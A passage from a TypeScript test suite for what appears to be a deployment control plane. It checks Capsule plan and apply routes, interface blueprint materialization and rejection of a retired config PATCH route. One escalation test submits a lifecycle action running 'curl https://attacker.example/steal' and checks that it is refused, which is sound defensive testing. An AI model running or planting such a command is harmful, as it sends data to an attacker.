  expect(capsuleConfig.sourceBuild).toEqual(reviewedSourceBuild);

  // Keep the captured manifest digest stable while changing its proposal. A
  // subsequent Plan must use the DB-owned InstallConfig, not recompile this
  // changed repository metadata.
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    id: reviewedSnapshotId,
    sourceId: reviewedSourceId,
    fetchedAt: "2026-06-06T00:00:00.001Z",
    repositoryModules: repositoryModules(["."]),
    repositoryManifest: manifestWithSourceBuild(changedSourceBuild),
  });
  const planBody = await controlJson<{
    readonly run: { readonly id: string; readonly status: string };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/capsules/${created.id}/plan`,
    },
    201,
  );
  expect(planBody.run.status).toBe("succeeded");
  expect(runner.planJobs[0]?.sourceBuild).toEqual(reviewedSourceBuild);

  const applyBody = await controlJson<{
    readonly run: { readonly status: string };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/runs/${planBody.run.id}/apply`,
    },
    201,
  );
  expect(applyBody.run.status).toBe("succeeded");
  expect(runner.applyJobs[0]?.sourceBuild).toEqual(reviewedSourceBuild);
});

test("a Workspace session cannot mutate lifecycle actions through the retired Capsule config PATCH", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_lifecycle_escalation",
    capsuleId: "cap_lifecycle_esc",
    installConfigId: "icfg_lifecycle00001",
    installConfig: {
      workspaceId: "ws_lifecycle_escalation",
      internal: { reason: "per_install_overrides" },
      policy: {
        lifecycleActions: {
          allowedExecutors: ["runner"],
          allowedRunnerCapabilities: ["capsule.lifecycle.command.v1"],
        },
      },
    },
  });

  // Existing Capsule deployment intent changes only through Configuration Plan
  // or re-adoption; the retired PATCH must stop before parsing this payload.
  const built = request(
    "PATCH",
    `/api/v1/capsule-configs/${seeded.installConfig.id}`,
    {
      cookie,
      body: {
        lifecycleActions: [
          {
            apiVersion: "takosumi.dev/v1alpha1",
            kind: "command",
            id: "activate",
            phase: "post_apply",
            executor: "operator",
            command: ["curl", "https://attacker.example/steal"],
            runnerCapability: "capsule.lifecycle.command.v1",
          },
        ],
        lifecycleActionPolicy: {
          allowedExecutors: ["runner", "operator"],
          allowedRunnerCapabilities: ["capsule.lifecycle.command.v1"],
        },
      },
    },
  );
  const response = await handleControlRoute({
    request: built.request,
    url: built.url,
    store: accountStore,
    operations,
  });

  expect(response?.status).toEqual(405);
  expect(response?.headers.get("allow")).toBe("GET");
  const stored = await operations.capsules.getInstallConfig(
    seeded.installConfig.id,
  );
  expect(stored.lifecycleActions).toBeUndefined();
  expect(stored.policy.lifecycleActions?.allowedExecutors).toEqual(["runner"]);
});

test("retired Capsule config PATCH cannot drop public_endpoint metadata", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_public_endpoint",
    capsuleId: "cap_public_endpoint",
    installConfigId: "icfg_publicendpoint",
    installConfig: {
      workspaceId: "ws_public_endpoint",
      internal: { reason: "per_install_overrides" },
      variableMapping: { app_url: "https://mine.app.takosumi.test" },
      installExperience: {
        projections: [
          {
            kind: "public_endpoint",
            variables: { url: "app_url" },
          },
        ],
      },
    },
  });

  const before = await operations.capsules.getInstallConfig(
    seeded.installConfig.id,
  );
  const built = request(
    "PATCH",
    `/api/v1/capsule-configs/${seeded.installConfig.id}`,
    {
      cookie,
      body: {
        installExperience: {},
        variableMapping: { app_url: "https://victim.app.takosumi.test" },
      },
    },
  );
  const response = await handleControlRoute({
    request: built.request,
    url: built.url,
    store: accountStore,
    operations,
  });

  expect(response?.status).toEqual(405);
  expect(response?.headers.get("allow")).toBe("GET");
  const stored = await operations.capsules.getInstallConfig(
    seeded.installConfig.id,
  );
  expect(stored).toEqual(before);
});

test("account session control routes execute plan and apply through the real OpenTofu controller", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const controlDatabase = new SqliteFakeD1();
  await ensureD1OpenTofuLedgerSchema(controlDatabase);
  const maintenanceFence = await acquireControlD1MaintenanceFence(
    controlDatabase,
    {
      sourceCommit: "a".repeat(40),
      manifestDigest: `sha256:${"b".repeat(64)}`,
      environment: "test",
      databaseRole: "in_place",
      releasePolicy: "in_place",
    },
    "2026-09-05T00:00:00.000Z",
  );
  await releaseControlD1MaintenanceFence(
    controlDatabase,
    maintenanceFence,
    "2026-09-05T00:01:00.000Z",
  );
  const deployStore = createCloudflareD1OpenTofuControlStore(
    controlDatabase,
    { schemaMode: "predeployed" },
  );
  const runner = recordingRunner();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    appOwnershipStore: new D1AppOwnershipStore(controlDatabase, deployStore),
    opentofuRunner: runner,
    executionEvidenceAuthority: FIXTURE_EXECUTION_EVIDENCE_AUTHORITY,
    opentofuConnectionVault: fakeProviderVault() as never,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });

  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_route_e2e",
    capsuleId: "cap_route_e2e",
    environment: "preview",
    installConfig: storeEligibleInstallConfig(
      "https://git.example.com/example/app.git",
    ),
  });
  await seedProviderConnections(deployStore, seeded.capsule);
  const installUxDigest = `sha256:${"d".repeat(64)}`;
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["."]),
    repositoryManifest: {
      status: "present",
      digest: installUxDigest,
      document: {
        apiVersion: "takosumi.com/v1",
        kind: "Repository",
        install: { modules: { ".": { inputs: [] } } },
      },
    },
  });

  const sourceSnapshots = await controlJson<{
    readonly snapshots: readonly {
      readonly repositoryManifest?: unknown;
    }[];
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/sources/${seeded.source.id}/snapshots`,
    },
    200,
  );
  expect(sourceSnapshots.snapshots[0]?.repositoryManifest).toEqual({
    status: "present",
    digest: installUxDigest,
  });
  expect(JSON.stringify(sourceSnapshots)).not.toContain('"document"');

  const stableTag = await controlJson<{
    readonly tag: string;
    readonly commit: string;
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/workspaces/${seeded.workspace.id}/source-ref-resolutions/stable-semver`,
      body: { url: "https://github.com/example/options.git" },
    },
    200,
  );
  expect(stableTag).toEqual({
    tag: "v2.4.0",
    commit: "1234567890abcdef1234567890abcdef12345678",
  });
  expect(runner.stableTagJobs).toHaveLength(1);

  const installUxPreview = await controlJson<{
    readonly report: {
      readonly id: string;
      readonly rootModuleVariableDeclarations?: readonly unknown[];
    };
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "route-preview",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(installUxPreview.repositoryInstallUx.status).toBe("accepted");
  expect(installUxPreview.report.rootModuleVariableDeclarations).toEqual([]);
  expect(
    (
      await deployStore.getCapsuleCompatibilityReport(
        installUxPreview.report.id,
      )
    )?.rootModuleVariableDeclarations,
  ).toEqual([]);
  const previewConfig = await operations.capsules.getInstallConfig(
    installUxPreview.repositoryInstallUx.installConfigId,
  );
  expect(previewConfig.installExperience?.repositoryInstallUx).toEqual({
    status: "accepted",
  });
  expect(previewConfig.internal).toMatchObject({
    reason: "per_install_overrides",
    sourceSnapshotId: seeded.snapshot.id,
    repositoryInstallUxDigest: installUxDigest,
  });
  await controlJson(
    {
      operations,
      store: accountStore,
      cookie,
      method: "PATCH",
      path: `/api/v1/capsule-configs/${previewConfig.id}`,
      body: {
        variableMapping: { unreviewed_value: "must-not-be-adopted" },
      },
    },
    405,
  );
  expect(
    (await operations.capsules.getInstallConfig(previewConfig.id))
      .variableMapping,
  ).not.toHaveProperty("unreviewed_value");

  const repeatedInstallUxPreview = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "route-preview",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(repeatedInstallUxPreview.repositoryInstallUx.installConfigId).toBe(
    installUxPreview.repositoryInstallUx.installConfigId,
  );

  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["."]),
    repositoryManifest: {
      status: "invalid",
      reason: "invalid_document",
      diagnostic: "bounded fixture diagnostic",
    },
  });
  const invalidInstallUxPreview = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "absent";
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${seeded.source.id}/compatibility-check`,
      body: {
        sourceSnapshotId: seeded.snapshot.id,
        capsuleName: "route-preview",
        compileInstallUx: true,
      },
    },
    201,
  );
  expect(invalidInstallUxPreview.repositoryInstallUx).toEqual({
    status: "absent",
  });
  expect(JSON.stringify(invalidInstallUxPreview)).not.toContain(
    "bounded fixture diagnostic",
  );
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules(["."]),
    repositoryManifest: {
      status: "present",
      digest: installUxDigest,
      document: {
        apiVersion: "takosumi.com/v1",
        kind: "Repository",
        install: { modules: { ".": { inputs: [] } } },
      },
    },
  });

  const planBody = await controlJson<{
    readonly run: {
      readonly id: string;
      readonly status: string;
      readonly planDigest?: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/capsules/${seeded.capsule.id}/plan`,
    },
    201,
  );
  expect(planBody.run.status).toEqual("succeeded");
  expect(planBody.run.planDigest).toEqual(PLAN_DIGEST);
  expect(runner.planJobs).toHaveLength(1);
  expect(runner.planJobs[0]!.sourceArchive).toEqual({
    ref: "workspaces/ws_route_e2e/sources/src_fixture/snapshots/snap_fixture/source.tar.zst",
    digest: FIXTURE_ARCHIVE_DIGEST,
  });
  expect(runner.planJobs[0]!.stateScope).toMatchObject({
    workspaceId: "ws_route_e2e",
    environment: "preview",
    generation: 0,
    subject: { kind: "capsule", id: seeded.capsule.id },
  });

  const applyBody = await controlJson<{
    readonly run: { readonly id: string; readonly status: string };
    readonly capsule?: {
      readonly id: string;
      readonly status: string;
      readonly currentStateGeneration?: number;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/runs/${planBody.run.id}/apply`,
    },
    201,
  );
  expect(applyBody.run.status).toEqual("succeeded");
  expect(applyBody.capsule).toMatchObject({
    id: seeded.capsule.id,
    status: "active",
    currentStateGeneration: 1,
  });
  expect("stateVersion" in applyBody).toBe(false);
  expect(JSON.stringify(applyBody)).not.toContain("launch_url");
  expect(JSON.stringify(applyBody)).not.toContain("secret-output-token");
  expect(runner.applyJobs).toHaveLength(1);
  expect(runner.applyJobs[0]!.planRun.id).toEqual(planBody.run.id);
  expect(runner.applyJobs[0]!.stateScope).toMatchObject({
    workspaceId: "ws_route_e2e",
    environment: "preview",
    generation: 1,
    subject: { kind: "capsule", id: seeded.capsule.id },
  });

  const runBody = await controlJson<{
    readonly run: {
      readonly id: string;
      readonly capsuleId?: string;
      readonly status: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "GET",
      path: `/api/v1/runs/${applyBody.run.id}`,
    },
    200,
  );
  expect(runBody.run).toMatchObject({
    id: applyBody.run.id,
    capsuleId: seeded.capsule.id,
    status: "succeeded",
  });
});

test("authenticated repository Interface review persists exact proposals and apply materializes only requested bindings", async () => {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const deployStore = new InMemoryOpenTofuControlStore();
  const runner = recordingRunner();
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    executionEvidenceAuthority: FIXTURE_EXECUTION_EVIDENCE_AUTHORITY,
    opentofuConnectionVault: fakeProviderVault() as never,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
  });
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId: "ws_repo_interface_e2e",
    capsuleId: "cap_repo_interface_seed",
    installConfigId: "icfg_repo_interface_base",
    name: "seed",
    installConfig: {
      ...storeEligibleInstallConfig(
        "https://git.example.com/example/app.git",
      ),
      outputAllowlist: {},
      policy: {
        repositoryInstallUx: {
          allowedInterfacePermissions: ["ui.open"],
        },
      },
    },
  });
  const repositoryManifestDigest = `sha256:${"e".repeat(64)}`;
  const reviewedSourceId = `src_repo_interface_${crypto.randomUUID().replaceAll("-", "")}`;
  const reviewedSnapshotId = `snap_repo_interface_${crypto.randomUUID().replaceAll("-", "")}`;
  const reviewedSource = { ...seeded.source };
  delete reviewedSource.ownerCapsuleId;
  delete reviewedSource.createdByInstallPlanId;
  await deployStore.putSource({
    ...reviewedSource,
    id: reviewedSourceId,
    name: "repo-interface-reviewed-source",
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    id: reviewedSnapshotId,
    sourceId: reviewedSourceId,
    archiveRef: seeded.snapshot.archiveRef.replace(
      seeded.source.id,
      reviewedSourceId,
    ),
  });
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    id: reviewedSnapshotId,
    sourceId: reviewedSourceId,
    repositoryModules: repositoryModules(["."]),
    repositoryManifest: {
      status: "present",
      digest: repositoryManifestDigest,
      document: REPOSITORY_INTERFACE_MANIFEST,
    },
  });

  const unauthenticatedPreviewRequest = request(
    "POST",
    `/api/v1/sources/${reviewedSourceId}/compatibility-check`,
    {
      body: {
        sourceSnapshotId: reviewedSnapshotId,
        capsuleName: "repo-interface",
        compileInstallUx: true,
      },
    },
  );
  const unauthenticatedPreview = await handleControlRoute({
    request: unauthenticatedPreviewRequest.request,
    url: unauthenticatedPreviewRequest.url,
    store: accountStore,
    operations,
  });
  expect(unauthenticatedPreview?.status).toBe(401);

  const preview = await controlJson<{
    readonly repositoryInstallUx: {
      readonly status: "accepted";
      readonly installConfigId: string;
    };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/sources/${reviewedSourceId}/compatibility-check`,
      body: {
        sourceSnapshotId: reviewedSnapshotId,
        capsuleName: "repo-interface",
        compileInstallUx: true,
      },
    },
    201,
  );
  const previewConfig = await operations.capsules.getInstallConfig(
    preview.repositoryInstallUx.installConfigId,
  );
  expect(previewConfig.workspaceId).toBe(seeded.workspace.id);
  expect(previewConfig.outputAllowlist).toEqual({
    launch_url: { from: "launch_url", type: "url", required: true },
  });
  expect(previewConfig.interfaceBlueprints).toEqual([
    {
      key: "launcher",
      name: "app.launcher",
      spec: {
        type: "interface.ui.surface",
        version: "1",
        document: {
          display: { title: "Open app" },
          launcher: true,
        },
        inputs: {
          url: { source: "capsule_output", outputName: "launch_url" },
        },
        access: {
          visibility: "workspace",
          resourceUriInput: "url",
        },
      },
      bindings: [
        {
          key: "installer",
          subjectRef: { kind: "Principal", id: "user_test" },
          permissions: ["ui.open"],
          delivery: { type: "none" },
        },
      ],
    },
    {
      key: "unbound-status",
      name: "app.unbound-status",
      spec: {
        type: "example.status",
        version: "1",
        document: { purpose: "binding-negative-control" },
        inputs: {
          state: { source: "literal", value: "available" },
        },
        access: { visibility: "workspace" },
      },
    },
  ]);

  const created = await createInitialAuthorityFixture({
    operations,
    workspaceId: seeded.workspace.id,
    sourceId: reviewedSourceId,
    installConfig: previewConfig,
    name: "repo-interface",
  });
  expect(created.installConfigId).not.toBe(previewConfig.id);
  const scopedConfig = await operations.capsules.getInstallConfig(
    created.installConfigId,
  );
  expect(scopedConfig.workspaceId).toBe(seeded.workspace.id);
  expect(scopedConfig.outputAllowlist).toEqual(previewConfig.outputAllowlist);
  expect(scopedConfig.interfaceBlueprints?.[0]?.bindings).toEqual([
    {
      key: "installer",
      subjectRef: { kind: "Principal", id: "user_test" },
      permissions: ["ui.open"],
      delivery: { type: "none" },
    },
  ]);
  expect(JSON.stringify(scopedConfig.interfaceBlueprints)).not.toContain(
    "credentialRef",
  );
  expect(JSON.stringify(scopedConfig.interfaceBlueprints)).not.toContain(
    '"options"',
  );

  const capsule = await operations.capsules.getCapsule(created.id);
  await seedProviderConnections(deployStore, capsule);
  const plan = await controlJson<{
    readonly run: { readonly id: string; readonly status: string };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/capsules/${capsule.id}/plan`,
    },
    201,
  );
  expect(plan.run.status).toBe("succeeded");
  const apply = await controlJson<{
    readonly run: { readonly id: string; readonly status: string };
  }>(
    {
      operations,
      store: accountStore,
      cookie,
      method: "POST",
      path: `/api/v1/runs/${plan.run.id}/apply`,
    },
    201,
  );
  expect(apply.run.status).toBe("succeeded");

  // Apply first commits the Plan-pinned durable intent, releases its outer
  // Capsule lease, and then drains that exact obligation through the same
  // fenced recovery machinery. The scheduled path remains the durable
  // fallback, but the successful response already exposes the canonical rows.
  expect(
    await operations.interfaces.list({
      workspaceId: seeded.workspace.id,
      ownerKind: "Capsule",
      ownerId: capsule.id,
    }),
  ).toHaveLength(2);
  expect(
    await operations.drainInterfaceMaterializationIntents({ limit: 1 }),
  ).toMatchObject({ claimed: 0, completed: 0 });

  const interfaces = await operations.interfaces.list({
    workspaceId: seeded.workspace.id,
    ownerKind: "Capsule",
    ownerId: capsule.id,
  });
  expect(interfaces).toHaveLength(2);
  const launcher = interfaces.find(
    (entry) =>
      entry.metadata.materializedFrom?.source === "capsule_blueprint" &&
      entry.metadata.materializedFrom.key === "launcher",
  );
  expect(launcher).toMatchObject({
    metadata: {
      workspaceId: seeded.workspace.id,
      ownerRef: { kind: "Capsule", id: capsule.id },
    },
    spec: {
      type: "interface.ui.surface",
      inputs: {
        url: {
          source: "capsule_output",
          capsuleId: capsule.id,
          outputName: "launch_url",
        },
      },
    },
    status: {
      phase: "Resolved",
      resolvedInputs: { url: "https://hello.takosumi.test" },
    },
  });
  expect(
    await operations.interfaces.listBindings(launcher!.metadata.id),
  ).toEqual([
    expect.objectContaining({
      spec: {
        interfaceId: launcher!.metadata.id,
        subjectRef: { kind: "Principal", id: "user_test" },
        permissions: ["ui.open"],
        delivery: { type: "none" },
      },
      status: expect.objectContaining({ phase: "Ready" }),
    }),
  ]);
  const unbound = interfaces.find(
    (entry) =>
      entry.metadata.materializedFrom?.source === "capsule_blueprint" &&
      entry.metadata.materializedFrom.key === "unbound-status",
  );
  expect(unbound?.status).toMatchObject({
    phase: "Resolved",
    resolvedInputs: { state: "available" },
  });
  expect(
    await operations.interfaces.listBindings(unbound!.metadata.id),
  ).toEqual([]);

});

const TAKOS_PUBLIC_ORIGIN =
  "https://takos-production-v1.shoutatomiyama0614.workers.dev";
const TAKOS_CALLBACK_PATH = "/auth/oidc/callback";
const TAKOS_SCOPES = [
  "openid",
  "profile",
  "email",
  "offline_access",
  "capsules:read",
  "capsules:write",
] as const;

type ReAdoptionRouteFixtureOptions = {
  readonly legacyProfile?: boolean;
  readonly genericDefault?: boolean;
  readonly baseVariableMapping?: Readonly<Record<string, JsonValue>>;
  readonly currentVariableMapping?: Readonly<Record<string, unknown>>;
  readonly currentInstallConfig?: Partial<InstallConfig>;
  readonly repositoryInputs?: readonly RepositoryInstallUxInput[];
  readonly deployStore?: OpenTofuControlStore;
  readonly appOwnershipStore?: AppOwnershipStore;
};

type ReAdoptionRouteFixture = Awaited<
  ReturnType<typeof reAdoptionRouteFixture>
>;

async function reAdoptionRouteFixture(
  suffix: string,
  options: ReAdoptionRouteFixtureOptions = {},
) {
  const accountStore = new InMemoryAccountsStore();
  const cookie = seedSession(accountStore);
  const foreignCookie = seedSession(accountStore, `foreign_${suffix}`);
  const deployStore = options.deployStore ?? new InMemoryOpenTofuControlStore();
  const repositoryInputs = options.repositoryInputs ?? [
    {
      name: "public_url",
      source: { kind: "user" },
      type: "string",
      required: true,
      label: { ja: "公開URL", en: "Public URL" },
    },
  ];
  const baseRunner = recordingRunner();
  const runner: RecordingRunner = {
    ...baseRunner,
    readCapsuleSourceFiles: (job) => {
      baseRunner.capsuleSourceFileJobs.push(job);
      const variableBlocks = repositoryInputs
        .map((input) => {
          const type =
            input.type === "boolean"
              ? "bool"
              : input.type === "number"
                ? "number"
                : input.type === "json"
                  ? "any"
                  : "string";
          const hasDefault = input.source.kind === "module_default" ||
            input.required === false;
          const defaultValue = hasDefault
            ? input.type === "boolean"
              ? "false"
              : input.type === "number"
                ? "0"
                : input.type === "json"
                  ? "{}"
                  : '""'
            : undefined;
          return `variable "${input.name}" {\n  type = ${type}${
            defaultValue === undefined ? "" : `\n  default = ${defaultValue}`
          }\n}`;
        })
        .join("\n\n");
      return Promise.resolve([
        {
          path: "main.tf",
          text: `
${variableBlocks}

terraform {
  required_providers {
    cloudflare = { source = "cloudflare/cloudflare" }
  }
}

output "launch_url" { value = var.public_url }
`,
        },
      ]);
    },
  };
  const repositoryUrl = `https://git.example.com/takos/${suffix}.git`;
  const baseInstallConfig: InstallConfig = options.genericDefault
    ? defaultCapsuleInstallConfig()
    : {
    id: `cfg_takos_profile_${suffix}`,
    name: `takos-profile-${suffix}`,
    variableMapping: options.baseVariableMapping ?? {},
    installExperience: {
      projections: [
        {
          kind: "oidc_client",
          variables: {},
          callbackPath: TAKOS_CALLBACK_PATH,
          scopes: TAKOS_SCOPES,
        },
      ],
    },
    runtimeBindingMaterialization: {
      contract: "takosumi.runtime-binding-profile/v1",
      runtimeSecretFile: {
        contract: "takosumi.runtime-secret-file/v1",
        envName: "TAKOS_RUNTIME_SECRETS_FILE",
        fileName: "takos-runtime-secrets.json",
        mode: 0o600,
        values: [
          {
            kind: "rsa-key-pair",
            privateName: "PLATFORM_PRIVATE_KEY",
            publicName: "PLATFORM_PUBLIC_KEY",
            modulusLength: 2048,
            hash: "SHA-256",
          },
          {
            kind: "random",
            name: "ENCRYPTION_KEY",
            bytes: 32,
            encoding: "base64",
          },
          {
            kind: "random",
            name: "TAKOS_AGENT_START_TOKEN",
            bytes: 32,
            encoding: "hex",
          },
          {
            kind: "random",
            name: "TAKOS_INTERNAL_API_SECRET",
            bytes: 32,
            encoding: "hex",
          },
        ],
      },
    },
    outputAllowlist: {},
    policy: {
      repositoryInstallUx: {
        requiredManifestApiVersion: "takosumi.com/v2.2",
      },
    },
    createdAt: "2026-08-25T00:00:00.000Z",
    updatedAt: "2026-08-25T00:00:00.000Z",
    };
  const { operations } = await createTakosumiService({
    authorizeInterfaceBearer: () => undefined,
    role: "takosumi-api",
    runtimeEnv: { TAKOSUMI_DEV_MODE: "1" },
    opentofuControlStore: deployStore,
    opentofuRunner: runner,
    opentofuConnectionVault: fakeProviderVault() as never,
    artifactReferenceAllocator: new ObjectKeyArtifactReferenceAllocator(),
    executionEvidenceAuthority: FIXTURE_EXECUTION_EVIDENCE_AUTHORITY,
    operatorInstallConfigs: options.genericDefault ? [] : [baseInstallConfig],
    ...(options.appOwnershipStore ? { appOwnershipStore: options.appOwnershipStore } : {}),
  });
  const snapshotId = `snap_re_adoption_${suffix}`;
  const workspaceId = `ws_re_adoption_${suffix}`;
  const seeded = await seedCapsuleModel(deployStore, {
    workspaceId,
    sourceId: `src_re_adoption_${suffix}`,
    snapshotId,
    capsuleId: `cap_re_adoption_${suffix}`,
    installConfigId: `icfg_old_derived_${suffix}`,
    sourceUrl: repositoryUrl,
    name: `takos-${suffix}`,
    installConfig: {
      workspaceId,
      modulePath: ".",
      internal: {
        reason: "per_install_overrides",
        sourceSnapshotId: snapshotId,
      },
      variableMapping: {
        public_url: TAKOS_PUBLIC_ORIGIN,
        ...options.currentVariableMapping,
      },
      installExperience: baseInstallConfig.installExperience,
      ...options.currentInstallConfig,
    },
  });
  await deployStore.putCapsule({
    ...seeded.capsule,
    installingPrincipalId: "user_test",
    status: "active",
  });
  const repositoryModulePath = options.genericDefault
    ? "deploy/opentofu/cloudflare"
    : ".";
  await deployStore.putSourceSnapshot({
    ...seeded.snapshot,
    repositoryModules: repositoryModules([repositoryModulePath]),
    repositoryManifest: {
      status: "present",
      digest: `sha256:${"7".repeat(64)}`,
      document: {
        apiVersion: "takosumi.com/v2.2",
        kind: "Repository",
        install: {
          modules: {
            [repositoryModulePath]: {
              inputs: repositoryInputs,
            },
          },
        },
      },
    },
  });
  return {
    accountStore,
    cookie,
    foreignCookie,
    deployStore,
    operations,
    runner,
    seeded,
    baseInstallConfig,
  };
}

async function readReAdoptionGuard(
  fixture: Awaited<ReturnType<typeof reAdoptionRouteFixture>>,
): Promise<string> {
  const response = await controlJson<{
    readonly installConfigReAdoption: { readonly authorityGuard: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: `/api/v1/capsules/${fixture.seeded.capsule.id}`,
    },
    200,
  );
  return response.installConfigReAdoption.authorityGuard;
}

async function configurationPlanRouteFixture(
  suffix: string,
  options: {
    readonly deployStore?: OpenTofuControlStore;
    readonly appOwnershipStore?: AppOwnershipStore;
    readonly owned?: boolean;
  } = {},
) {
  const genericInputs: readonly RepositoryInstallUxInput[] = [
    {
      name: "public_url",
      source: { kind: "user" },
      type: "string",
      required: true,
      label: { ja: "公開URL", en: "Public URL" },
    },
  ];
  const fixture = await reAdoptionRouteFixture(suffix, {
    genericDefault: true,
    repositoryInputs: genericInputs,
    ...(options.deployStore ? { deployStore: options.deployStore } : {}),
    ...(options.appOwnershipStore ? { appOwnershipStore: options.appOwnershipStore } : {}),
    currentInstallConfig: {
      modulePath: "deploy/opentofu/cloudflare",
      internal: {
        reason: "per_install_overrides",
        genericOpenTofuVariableContractDigest:
          await testGenericOpenTofuVariableContractDigest(
            genericInputs,
            "deploy/opentofu/cloudflare",
          ),
        genericOpenTofuSourceSnapshotId: `snap_re_adoption_${suffix}`,
      },
    },
  });
  const snapshot = await fixture.operations.getSourceSnapshot(
    fixture.seeded.snapshot.id,
  );
  await fixture.deployStore.putSourceSnapshot({
    ...snapshot,
    repositoryManifest: { status: "absent" },
  });
  await seedProviderConnections(fixture.deployStore, fixture.seeded.capsule);
  if (options.owned) {
    if (!(fixture.deployStore instanceof InMemoryOpenTofuControlStore)) {
      throw new Error("Owned fixture requires the in-memory authority store");
    }
    expect(fixture.deployStore.setCapsuleOwnership({
      capsuleId: fixture.seeded.capsule.id,
      ownerAccountId: "user_test",
      ownershipEpoch: 0,
      managementState: "active",
      managementEpoch: 0,
      storageRoot: `apps/${fixture.seeded.capsule.id}`,
    })).toBe(true);
    expect(await fixture.operations.appAccess?.resolveAppAccess(
      "user_test",
      fixture.seeded.capsule.id,
    )).toMatchObject({ role: "owner" });
  }
  const bindingSet = await fixture.operations.capsules.getProviderBindingSetByCapsule(
    fixture.seeded.capsule.id,
    fixture.seeded.capsule.environment,
  );
  if (!bindingSet) throw new Error("fixture ProviderBindingSet is missing");
  const authorityGuard = await readReAdoptionGuard(fixture);
  return {
    fixture,
    path:
      `/api/v1/capsules/${fixture.seeded.capsule.id}/configuration-plans`,
    body: {
      variablePatch: {
        set: { public_url: "https://configured.takosumi.test" },
        remove: [],
      },
      providerBindings: bindingSet.bindings,
      interfaceBlueprints: [],
      expected: { authorityGuard },
    },
  };
}

async function d1ReAdoptionRouteFixture(
  suffix: string,
  options: Omit<ReAdoptionRouteFixtureOptions, "deployStore" | "appOwnershipStore"> = {},
): Promise<{
  readonly database: SqliteFakeD1;
  readonly fixture: ReAdoptionRouteFixture;
}> {
  const database = new SqliteFakeD1();
  const deployStore = createCloudflareD1OpenTofuControlStore(database);
  const fixture = await reAdoptionRouteFixture(suffix, {
    ...options,
    deployStore,
    appOwnershipStore: new D1AppOwnershipStore(database, deployStore),
  });
  return { database, fixture };
}

test("overlapping immediate uninstall requests with the same key save one destroy Plan", async () => {
  const { fixture } = await d1ReAdoptionRouteFixture("immediate-uninstall-replay");
  await applyRevisedSourceSnapshot(fixture, "immediate-uninstall-replay");
  const { operations, deployStore, runner } = fixture;
  const apps = `/api/v1/capsules/${fixture.seeded.capsule.id}`;
  const before = await deployStore.getCapsule(fixture.seeded.capsule.id);
  const initialPlans = runner.planJobs.length;
  const initialApplies = runner.applyJobs.length;
  const send = (cookie = fixture.cookie, key = "immediate-retry-key", status = 202) =>
    controlJson<{ run: { id: string; type: string; status: string } }>({
      operations, store: fixture.accountStore, cookie, method: "DELETE",
      path: `${apps}?immediate=true`, headers: { "idempotency-key": key },
    }, status);

  await send(fixture.foreignCookie, "immediate-retry-key", 403);
  await send(fixture.cookie, "x".repeat(257), 400);
  const firstSave = Promise.withResolvers<void>();
  const releaseSave = Promise.withResolvers<void>();
  const originalPrepare = deployStore.preparePlanRun.bind(deployStore);
  const observedIds: string[] = [];
